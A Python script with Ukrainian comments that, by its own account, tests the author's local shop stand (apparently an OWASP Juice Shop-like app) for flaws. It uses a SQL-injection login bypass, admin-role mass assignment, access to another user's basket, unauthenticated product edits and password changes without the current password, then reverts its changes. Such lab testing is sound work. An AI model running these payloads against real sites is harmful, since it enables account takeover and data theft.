# ручна перевірка вразливостей на своєму стенді (127.0.0.1:3000)
# усі дані тестові, після перевірки все повертається назад
import base64
import time
import json
import urllib.request as u
import urllib.error

B = "http://127.0.0.1:3000"


def call(method, path, token=None, body=None):
    h = {"Content-Type": "application/json"}
    if token:
        h["Authorization"] = "Bearer " + token
    data = json.dumps(body).encode() if body is not None else None
    req = u.Request(B + path, data=data, headers=h, method=method)
    try:
        r = u.urlopen(req, timeout=10)
        return r.status, r.read().decode()
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode()


def login(email, password):
    s, b = call("POST", "/rest/user/login", body={"email": email, "password": password})
    return json.loads(b)["authentication"] if s == 200 else None


def role_of(token):
    return json.loads(base64.b64decode(token.split(".")[1] + "=="))["data"]["role"]


# два тестові покупці (якщо вже є, реєстрація просто не вдасться, вхід все одно спрацює)
for e, p in [("alice@test.local", "Alice-Pass-123"), ("bob@test.local", "Bob-Pass-123")]:
    call("POST", "/api/Users", body={"email": e, "password": p, "passwordRepeat": p, "securityAnswer": "x"})
alice = login("alice@test.local", "Alice-Pass-123")
bob = login("bob@test.local", "Bob-Pass-123")

print("T-01 sql-ін\u0027єкція у вході")
s, b = call("POST", "/rest/user/login", body={"email": "\u0027 OR true--", "password": "x"})
d = json.loads(b)["authentication"]
print("  вхід без пароля як", d["umail"], "роль", role_of(d["token"]), "\n")

print("T-02 реєстрація з роллю admin")
s, b = call("POST", "/api/Users", body={"email": f"evil-{int(time.time())}@test.local", "password": "Evil-Pass-123", "passwordRepeat": "Evil-Pass-123", "securityAnswer": "z", "role": "admin"})
print("  код", s, "роль створеного", json.loads(b)["data"]["role"], "\n")

print("T-05 чужий кошик")
s, b = call("GET", "/rest/basket/" + str(bob["bid"]), token=alice["token"])
print("  Alice (bid", alice["bid"], ") відкрила кошик", json.loads(b)["data"]["id"], "код", s, "\n")

print("T-21 список усіх користувачів")
s, b = call("GET", "/api/Users", token=alice["token"])
print("  код", s, "отримано записів", len(json.loads(b)["data"]), "\n")

print("T-20 зміна товару без входу")
old = json.loads(call("GET", "/api/Products/1")[1])["data"]["name"]
s, b = call("PUT", "/api/Products/1", body={"name": "test"})
print("  код", s, "назва з", repr(old), "стала", repr(json.loads(b)["data"]["name"]))
call("PUT", "/api/Products/1", body={"name": old})
print("  повернув назад\n")

print("T-07 зміна пароля без поточного")
s, b = call("GET", "/rest/user/change-password?new=New-Pass-999&repeat=New-Pass-999", token=alice["token"])
print("  код", s, "(поточний пароль не передавали)")
call("GET", "/rest/user/change-password?new=Alice-Pass-123&repeat=Alice-Pass-123", token=alice["token"])
print("  повернув назад")
